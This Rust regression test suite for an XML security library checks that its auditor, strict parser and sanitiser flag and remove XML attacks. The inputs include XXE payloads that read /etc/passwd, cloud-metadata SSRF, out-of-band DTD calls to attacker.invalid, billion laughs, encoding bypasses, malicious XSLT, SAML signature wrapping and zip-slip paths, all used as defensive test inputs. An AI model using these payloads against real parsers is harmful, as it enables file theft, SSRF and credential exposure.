// SPDX-License-Identifier: MIT OR Apache-2.0

//! OWASP XXE, XInclude, XSLT, encoding, ZIP, and XML Signature Wrapping (XSW) regression suite.

#[cfg(feature = "zip")]
mod common;

use sorane_xml::{
    DoctypePolicy, SecurityFindingCode, SecuritySeverity, XmlParseOptions, XmlSecurityAuditOptions,
    audit_xml_security, audit_xml_security_with_options, inspect_with_options,
};

#[test]
fn detects_classic_xxe_and_strict_parser_rejects() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert!(report.has_critical());
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::DoctypeInternalSubset));
    assert!(codes.contains(&SecurityFindingCode::ExternalEntityDeclaration));

    let res = inspect_with_options(
        payload,
        XmlParseOptions::default().with_doctype_policy(DoctypePolicy::RejectAll),
    );
    assert!(res.is_err(), "strict parser must reject classic XXE");
}

#[test]
fn detects_cloud_metadata_ssrf_xxe() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE req [
  <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<req>&ssrf;</req>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::ExternalEntityDeclaration
                && f.severity == SecuritySeverity::Critical)
    );
}

#[test]
fn detects_blind_oob_parameter_entity() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % dtd SYSTEM "https://attacker.invalid/evil.dtd">
  %dtd;
]>
<foo/>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::ParameterEntityDeclaration));
    assert!(codes.contains(&SecurityFindingCode::ExternalEntityDeclaration));
}

#[test]
fn detects_external_doctype_without_internal_subset() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root SYSTEM "https://attacker.invalid/external.dtd">
<root>ok</root>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::DoctypeExternalSystem)
    );
}

#[test]
fn detects_billion_laughs_entity_expansion() {
    let payload = br#"<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<lolz>&lol4;</lolz>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::EntityExpansionRisk)
    );

    let res = inspect_with_options(
        payload,
        XmlParseOptions::default().with_doctype_policy(DoctypePolicy::RejectAll),
    );
    assert!(res.is_err(), "strict parser must reject Billion Laughs");
}

#[test]
fn detects_utf16le_and_utf16be_xxe_bypasses() {
    let xml = r#"<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>"#;
    let mut utf16le = vec![0xFF, 0xFE];
    for u in xml.encode_utf16() {
        utf16le.extend_from_slice(&u.to_le_bytes());
    }
    let mut utf16be = vec![0xFE, 0xFF];
    for u in xml.encode_utf16() {
        utf16be.extend_from_slice(&u.to_be_bytes());
    }

    for bytes in [utf16le, utf16be] {
        let report = audit_xml_security(&bytes);
        assert!(!report.safe);
        assert!(report.blocked_by_strict_parser);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.code == SecurityFindingCode::ExternalEntityDeclaration)
        );
    }
}

#[test]
fn detects_utf7_encoding_bypass() {
    let declared = br#"<?xml version="1.0" encoding="utf-7"?><root/>"#;
    let r1 = audit_xml_security(declared);
    assert!(
        r1.findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::UnsafeXmlEncoding)
    );

    let shifted = b"+ADw-?xml version=+ACI-1.0+ACI-?+AD4-+ADw-root/+AD4-";
    let r2 = audit_xml_security(shifted);
    assert!(
        r2.findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::UnsafeXmlEncoding)
    );
}

#[test]
fn detects_xinclude_external_schema_location_and_stylesheet_pi() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="https://evil.invalid/steal.xsl"?>
<root xmlns:xi="http://www.w3.org/2001/XInclude"
      xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xsi:schemaLocation="urn:example https://evil.invalid/schema.xsd">
  <xi:include href="file:///etc/passwd" parse="text"/>
</root>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::ExternalStylesheetPi));
    assert!(codes.contains(&SecurityFindingCode::XIncludeDirective));
    assert!(codes.contains(&SecurityFindingCode::ExternalSchemaLocation));

    let no_schema = audit_xml_security_with_options(
        payload,
        &XmlSecurityAuditOptions::default().with_check_external_schema_location(false),
    );
    assert!(
        !no_schema
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::ExternalSchemaLocation)
    );
}

#[test]
fn detects_xslt_external_document_include_and_script_extensions() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:msxsl="urn:schemas-microsoft-com:xslt"
  xmlns:java="http://xml.apache.org/xalan/java">
  <xsl:include href="https://evil.invalid/evil.xsl"/>
  <msxsl:script language="JScript" implements-prefix="user">function f() {}</msxsl:script>
  <xsl:template match="/">
    <out><xsl:value-of select="document('http://169.254.169.254/latest/meta-data/')"/></out>
  </xsl:template>
</xsl:stylesheet>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.has_critical());
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::XsltExternalDocument));
    assert!(codes.contains(&SecurityFindingCode::XsltScriptExtension));
}

#[test]
fn detects_saml_xsw_and_duplicate_id_attributes() {
    let saml_xsw = br#"<?xml version="1.0" encoding="UTF-8"?>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
                xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
                xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
  <saml:Assertion ID="a1"><ds:Signature/></saml:Assertion>
  <saml:Assertion ID="a1"/>
</samlp:Response>"#;

    let report = audit_xml_security(saml_xsw);
    assert!(!report.safe);
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::DuplicateIdAttribute));
    assert!(codes.contains(&SecurityFindingCode::SignatureWrappingRisk));
}

#[test]
fn ignores_entity_syntax_inside_comments_and_cdata_and_accepts_benign_xml() {
    let benign = br#"<?xml version="1.0" encoding="UTF-8"?>
<!-- <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]> -->
<Doc>
  <Note><![CDATA[Example syntax: <!ENTITY xxe SYSTEM "file:///etc/passwd">]]></Note>
  <Amount>12500</Amount>
</Doc>"#;

    let report = audit_xml_security(benign);
    assert!(report.safe, "unexpected findings: {:?}", report.findings);
    assert!(!report.blocked_by_strict_parser);
    assert!(report.findings.is_empty());
}

#[test]
fn enforces_input_size_limit() {
    let opts = XmlSecurityAuditOptions::default().with_max_bytes(16);
    let report = audit_xml_security_with_options(b"<root>0123456789abcdef</root>", &opts);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert_eq!(
        report.findings[0].code,
        SecurityFindingCode::InputSizeLimitExceeded
    );
}

#[cfg(feature = "signature-verification")]
#[test]
fn signature_verification_rejects_xxe_payload() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<Doc><Signature xmlns="http://www.w3.org/2000/09/xmldsig#"/></Doc>"#;

    assert!(sorane_xml::verify_xml_signatures(payload).is_err());
}

#[cfg(feature = "xslt")]
#[test]
fn xslt_engine_rejects_xxe_and_external_document() {
    use sorane_xml::{PureRustXslt1Engine, XsltEngine, XsltOptions};

    let xxe_xml =
        r#"<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>"#;
    let simple_xsl = r#"<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><ok/></xsl:template></xsl:stylesheet>"#;
    assert!(
        PureRustXslt1Engine::new()
            .transform(xxe_xml, simple_xsl, None, &XsltOptions::default())
            .is_err()
    );

    let ssrf_xsl = r#"<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><out><xsl:value-of select="document('http://169.254.169.254/latest/meta-data/')"/></out></xsl:template></xsl:stylesheet>"#;
    let out =
        PureRustXslt1Engine::new().transform("<root/>", ssrf_xsl, None, &XsltOptions::default());
    // Either rejected or produces empty value without network I/O.
    if let Ok(result) = out {
        assert!(!result.content.contains("169.254.169.254"));
    }
}

#[cfg(feature = "zip")]
mod zip_audit {
    use super::common;

    use sorane_xml::{SecurityFindingCode, audit_zip_security};

    #[test]
    fn detects_xxe_inside_ooxml_or_zip_package() {
        let xxe = br#"<?xml version="1.0"?><!DOCTYPE d [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><d>&xxe;</d>"#;
        let zip = common::build_zip(&[(b"word/document.xml", true, xxe)]);
        let report = audit_zip_security(&zip);
        assert!(!report.safe);
        assert!(report.blocked_by_strict_parser);
        assert!(report.findings.iter().any(|f| {
            f.code == SecurityFindingCode::ExternalEntityDeclaration
                && f.location
                    .as_deref()
                    .is_some_and(|l| l.starts_with("word/document.xml:"))
        }));
    }

    #[test]
    fn detects_zip_slip_entry_path() {
        let zip = common::build_zip(&[(b"../../etc/cron.d/pwn", false, b"x")]);
        let report = audit_zip_security(&zip);
        assert!(!report.safe);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.code == SecurityFindingCode::ZipEntryUnsafePath)
        );
    }
}

#[test]
fn detects_charref_and_percent_encoded_stylesheet_pi_bypasses() {
    let encoded_payloads: &[&[u8]] = &[
        br#"<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="http&#x3a;//evil.invalid/steal.xsl"?>
<root/>"#,
        br#"<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="&#x68;ttp://169.254.169.254/latest/meta-data/"?>
<root/>"#,
        br#"<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="..&#x2f;..&#x2f;etc/passwd"?>
<root/>"#,
        br#"<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="..%2f..%2fetc/passwd"?>
<root/>"#,
        br#"<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="http%3a//evil.invalid/steal.xsl"?>
<root/>"#,
    ];

    for payload in encoded_payloads {
        let report = audit_xml_security(payload);
        assert!(
            !report.safe,
            "encoded stylesheet PI must be flagged unsafe: {}",
            String::from_utf8_lossy(payload)
        );
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.code == SecurityFindingCode::ExternalStylesheetPi),
            "expected ExternalStylesheetPi finding, got: {:?}",
            report.findings
        );
        let text = std::str::from_utf8(payload).unwrap();
        assert!(
            sorane_xml::xml_util::extract_stylesheet_href(text).is_none(),
            "extract_stylesheet_href must reject encoded external/traversal href"
        );
        let disarmed = sorane_xml::disarm_xml(payload, &sorane_xml::DisarmOptions::gov_document())
            .expect("disarm should succeed");
        assert!(disarmed.report.output_safe);
        assert!(!disarmed.xml.contains("xml-stylesheet"));
    }

    // Benign relative stylesheet PI including percent-encoded UTF-8 Japanese filename remains allowed.
    let benign = br#"<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="styles/%E7%94%B3%E8%AB%8B.xsl"?>
<root/>"#;
    let benign_report = audit_xml_security(benign);
    assert!(
        benign_report.safe,
        "benign relative stylesheet PI must remain safe: {:?}",
        benign_report.findings
    );
    assert_eq!(
        sorane_xml::xml_util::extract_stylesheet_href(std::str::from_utf8(benign).unwrap())
            .as_deref(),
        Some("styles/%E7%94%B3%E8%AB%8B.xsl")
    );
}

#[test]
fn detects_and_disarms_external_xml_base_and_active_xlink_references() {
    let xml_base_payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<root xml:base="http://169.254.169.254/latest/">
  <item>ok</item>
</root>"#;
    let report = audit_xml_security(xml_base_payload);
    assert!(!report.safe);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::ExternalXmlBase
                && f.severity == SecuritySeverity::High)
    );
    let disarmed =
        sorane_xml::disarm_xml(xml_base_payload, &sorane_xml::DisarmOptions::gov_document())
            .expect("disarm xml:base");
    assert!(disarmed.report.output_safe);
    assert!(!disarmed.xml.contains("xml:base"));

    let xlink_onload = br#"<?xml version="1.0" encoding="UTF-8"?>
<root xmlns:xlink="http://www.w3.org/1999/xlink">
  <ext xlink:type="simple" xlink:href="http://169.254.169.254/latest/" xlink:actuate="onLoad" xlink:show="embed"/>
  <js xlink:href="javascript:alert(1)"/>
  <local xlink:href="file:///etc/passwd"/>
</root>"#;
    let xlink_report = audit_xml_security(xlink_onload);
    assert!(!xlink_report.safe);
    assert_eq!(
        xlink_report
            .findings
            .iter()
            .filter(|f| f.code == SecurityFindingCode::ExternalXlinkReference)
            .count(),
        3
    );
    let disarmed_xlink =
        sorane_xml::disarm_xml(xlink_onload, &sorane_xml::DisarmOptions::gov_document())
            .expect("disarm active xlink");
    assert!(disarmed_xlink.report.output_safe);
    assert!(!disarmed_xlink.xml.contains("169.254.169.254"));
    assert!(!disarmed_xlink.xml.contains("javascript:"));
    assert!(!disarmed_xlink.xml.contains("file:///etc/passwd"));

    // Passive GML/XBRL/eCTD xlink:href references remain safe with zero false positives.
    let benign_xlink = br##"<?xml version="1.0" encoding="UTF-8"?>
<root xmlns:xlink="http://www.w3.org/1999/xlink">
  <loc xlink:type="locator" xlink:href="#pt1"/>
  <leaf xlink:href="m1/jp/10-cover/cover.pdf"/>
  <curve xlink:href="../lines/curves.xml#c1"/>
</root>"##;
    let benign_report = audit_xml_security(benign_xlink);
    assert!(
        benign_report.safe && benign_report.findings.is_empty(),
        "passive xlink references must not false-positive: {:?}",
        benign_report.findings
    );
}

#[test]
fn detects_and_disarms_xslt23_comment_bypass_extensions_and_doctype_system() {
    let hostile_xsl = br#"<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="3.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:ora="http://www.oracle.com/XSL/Transform/java/java.lang.Runtime">
  <xsl:output method="xml" doctype-system="http://evil.invalid/second-order.dtd"/>
  <xsl:use-package name="http://evil.invalid/pkg"/>
  <xsl:template match="/">
    <out>
      <xsl:value-of select="document(:nested (:c:) comment:)('http://169.254.169.254/latest/')"/>
      <xsl:value-of select="unparsed-text-lines('file:///etc/passwd')"/>
      <xsl:value-of select="json-doc('https://evil.invalid/data.json')"/>
    </out>
  </xsl:template>
</xsl:stylesheet>"#;

    let report = audit_xml_security(hostile_xsl);
    assert!(!report.safe);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::XsltScriptExtension),
        "expected Oracle XDK namespace detection, got: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .filter(|f| f.code == SecurityFindingCode::XsltExternalDocument)
            .count()
            >= 5,
        "expected doctype-system, use-package, comment-obfuscated document(), unparsed-text-lines(), json-doc(), got: {:?}",
        report.findings
    );

    let disarmed =
        sorane_xml::disarm_xml(hostile_xsl, &sorane_xml::DisarmOptions::strict()).expect("disarm");
    assert!(
        disarmed.report.output_safe,
        "disarmed XSL must be safe: {:?}",
        disarmed.report
    );
    assert!(!disarmed.xml.contains("second-order.dtd"));
    assert!(!disarmed.xml.contains("use-package"));
    assert!(!disarmed.xml.contains("169.254.169.254"));
    assert!(!disarmed.xml.contains("unparsed-text-lines"));
    assert!(!disarmed.xml.contains("json-doc"));

    // Standard W3C HTML 4.01 doctype-system under method="html" stays allowed.
    let benign_html_xsl = br#"<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="html" doctype-public="-//W3C//DTD HTML 4.01 Transitional//EN" doctype-system="http://www.w3.org/TR/html4/loose.dtd"/>
  <xsl:template match="/"><html><body>ok</body></html></xsl:template>
</xsl:stylesheet>"#;
    let benign_report = audit_xml_security(benign_html_xsl);
    assert!(
        benign_report.safe && benign_report.findings.is_empty(),
        "standard W3C HTML doctype-system must remain allowed: {:?}",
        benign_report.findings
    );

    #[cfg(feature = "xslt")]
    {
        use sorane_xml::{PureRustXslt1Engine, XsltEngine, XsltOptions};
        let engine = PureRustXslt1Engine::new();
        let evil_doctype_xsl = r#"<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
          <xsl:output method="xml" doctype-system="http://evil.invalid/xxe.dtd"/>
          <xsl:template match="/"><out>hi</out></xsl:template>
        </xsl:stylesheet>"#;
        assert!(
            engine
                .transform("<r/>", evil_doctype_xsl, None, &XsltOptions::default())
                .is_err(),
            "XSLT serializer must reject external doctype-system on XML output"
        );
        assert!(
            engine
                .transform(
                    "<r/>",
                    std::str::from_utf8(benign_html_xsl).unwrap(),
                    None,
                    &XsltOptions::default()
                )
                .is_ok(),
            "XSLT serializer must keep allowing standard W3C HTML4 doctype-system"
        );
    }
}

#[test]
fn schema_location_checks_pairs_and_traversal_and_detects_utf32_utf16be_and_malformed_utf8() {
    // Pair-aware schemaLocation: HTTP namespace URI with local relative schema is benign.
    let benign_moj = br#"<?xml version="1.0" encoding="UTF-8"?>
<root xmlns="http://www.moj.go.jp/MINJI/tizuxml"
      xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xsi:schemaLocation="http://www.moj.go.jp/MINJI/tizuxml tizuxml.xsd"/>"#;
    let benign_report = audit_xml_security(benign_moj);
    assert!(
        benign_report.safe && benign_report.findings.is_empty(),
        "namespace URI paired with local relative schema must not false-positive: {:?}",
        benign_report.findings
    );

    // Traversal path in xsi:noNamespaceSchemaLocation and xsi:schemaLocation location token.
    let traversal_schema = br#"<?xml version="1.0" encoding="UTF-8"?>
<root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xsi:noNamespaceSchemaLocation="../../../etc/passwd"/>"#;
    let trav_report = audit_xml_security(traversal_schema);
    assert!(
        trav_report
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::ExternalSchemaLocation),
        "traversal schemaLocation must be flagged: {:?}",
        trav_report.findings
    );
    let disarmed_trav =
        sorane_xml::disarm_xml(traversal_schema, &sorane_xml::DisarmOptions::strict())
            .expect("disarm traversal schemaLocation");
    assert!(!disarmed_trav.xml.contains("noNamespaceSchemaLocation"));

    // UTF-32LE and UTF-32BE BOMs are explicitly rejected as UnsafeXmlEncoding.
    let utf32le = [
        0xFF, 0xFE, 0x00, 0x00, b'<', 0, 0, 0, b'a', 0, 0, 0, b'/', 0, 0, 0, b'>', 0, 0, 0,
    ];
    let r_u32 = audit_xml_security(&utf32le);
    assert!(!r_u32.safe);
    assert!(
        r_u32
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::UnsafeXmlEncoding)
    );
    assert!(sorane_xml::decode_xml_bytes_strict(&utf32le).is_err());

    // BOM-less UTF-16BE starting directly with <!DOCTYPE (no <?xml prolog) is still detected as XXE.
    let raw_xxe = r#"<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>"#;
    let mut utf16be_no_bom = Vec::new();
    for u in raw_xxe.encode_utf16() {
        utf16be_no_bom.extend_from_slice(&u.to_be_bytes());
    }
    assert!(sorane_xml::xml_util::looks_like_xml(&utf16be_no_bom));
    let r_u16be = audit_xml_security(&utf16be_no_bom);
    assert!(!r_u16be.safe);
    assert!(
        r_u16be
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::ExternalEntityDeclaration),
        "BOM-less UTF-16BE XXE must be detected: {:?}",
        r_u16be.findings
    );

    // Malformed UTF-8 bytes inside encoding="UTF-8" XML must be flagged UnsafeXmlEncoding and rejected by strict CDR.
    let malformed_utf8 = b"<?xml version=\"1.0\" encoding=\"UTF-8\"?><r>\xFF\xFEbad</r>";
    let r_bad_utf8 = audit_xml_security(malformed_utf8);
    assert!(!r_bad_utf8.safe);
    assert!(
        r_bad_utf8
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::UnsafeXmlEncoding)
    );
    assert!(sorane_xml::disarm_xml(malformed_utf8, &sorane_xml::DisarmOptions::strict()).is_err());

    #[cfg(feature = "zip")]
    {
        let utf7 = b"+/v8+ADw-!DOCTYPE a [<!ENTITY x SYSTEM \"file:///etc/passwd\">]+AD4-";
        let zip = common::build_zip(&[
            (b"notes.txt", false, utf7),
            (b"hidden.txt", false, &utf16be_no_bom),
        ]);
        let zip_audit = sorane_xml::audit_zip_security(&zip);
        assert!(!zip_audit.safe);
        assert!(
            zip_audit
                .findings
                .iter()
                .any(|f| f.code == SecurityFindingCode::UnsafeXmlEncoding)
        );
        assert!(
            zip_audit
                .findings
                .iter()
                .any(|f| f.code == SecurityFindingCode::ExternalEntityDeclaration)
        );
        let disarmed_zip =
            sorane_xml::disarm_zip(&zip, &sorane_xml::DisarmOptions::strict()).expect("disarm zip");
        assert!(disarmed_zip.report.output_safe);
        assert!(disarmed_zip.retained_entries.is_empty());
    }
}

#[cfg(feature = "xslt")]
#[test]
fn normalize_rel_path_rejects_percent_encoded_traversal_and_schemes() {
    use sorane_xml::normalize_rel_path;

    for bad in [
        "%2e%2e%2fsecret.xml",
        "%2e%2e/secret.xml",
        "sub/%2e%2e/%2e%2e/secret.xml",
        "%252e%252e%252fsecret.xml",
        "%5c..%5csecret.xml",
        "http%3a%2f%2fevil.invalid/a.xsl",
        "%2fetc/passwd",
        "ok%00.xsl",
    ] {
        assert!(
            normalize_rel_path("dir", bad).is_err(),
            "normalize_rel_path must reject '{bad}'"
        );
    }

    assert_eq!(
        normalize_rel_path("dir", "sub/../style.xsl").expect("valid relative"),
        "dir/style.xsl"
    );
    assert_eq!(
        normalize_rel_path("dir", "%E6%A7%98%E5%BC%8F.xsl").expect("valid UTF-8 percent"),
        "dir/%E6%A7%98%E5%BC%8F.xsl"
    );
}
